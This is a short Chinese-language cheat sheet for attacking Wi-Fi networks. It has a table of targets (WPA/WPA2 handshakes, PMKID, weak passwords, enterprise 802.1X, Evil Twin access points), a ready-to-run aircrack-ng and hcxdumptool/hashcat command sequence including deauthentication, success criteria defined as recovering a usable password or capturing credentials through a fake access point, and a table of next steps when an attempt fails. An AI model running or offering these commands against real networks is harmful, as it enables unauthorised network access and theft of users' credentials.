## 决策表

| 目标 | 方法 | 前提 |
| --- | --- | --- |
| WPA/WPA2 握手 | 抓 4-way handshake | 能监听且有人连接 |
| PMKID | 抓 RSN IE | AP 支持 |
| 弱口令 | 字典/规则 | 有握手/PMKID |
| 企业网 | 证书/账号 | 802.1X 配置 |
| Evil Twin | 伪造 AP + 门户 | 独立网卡 |

## 最小可执行串

```bash
airmon-ng start wlan0
airodump-ng wlan0mon -w cap --bssid BSSID -c CH
# 等待握手或主动 deauth（只打目标 BSSID）
aircrack-ng -w WORDLIST cap-01.cap
# PMKID
hcxdumptool -i wlan0mon -o pmkid.pcapng --enable_status=1
hashcat -m 22000 pmkid.pcapng WORDLIST
```

## 判据

- `hit`：握手/PMKID 抓到且字典命中，得到可用口令
- 只抓到包不算；记录 BSSID、信道、加密类型
- Evil Twin：客户端连接到伪造 AP 并提交凭据

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 抓不到握手 | 换信道/等重连/调整 deauth |
| 无 PMKID | AP 不支持；改抓握手 |
| 字典不中 | 换规则/本地特征字典 |
| 企业网 | 转证书/账号面（802.1X） |
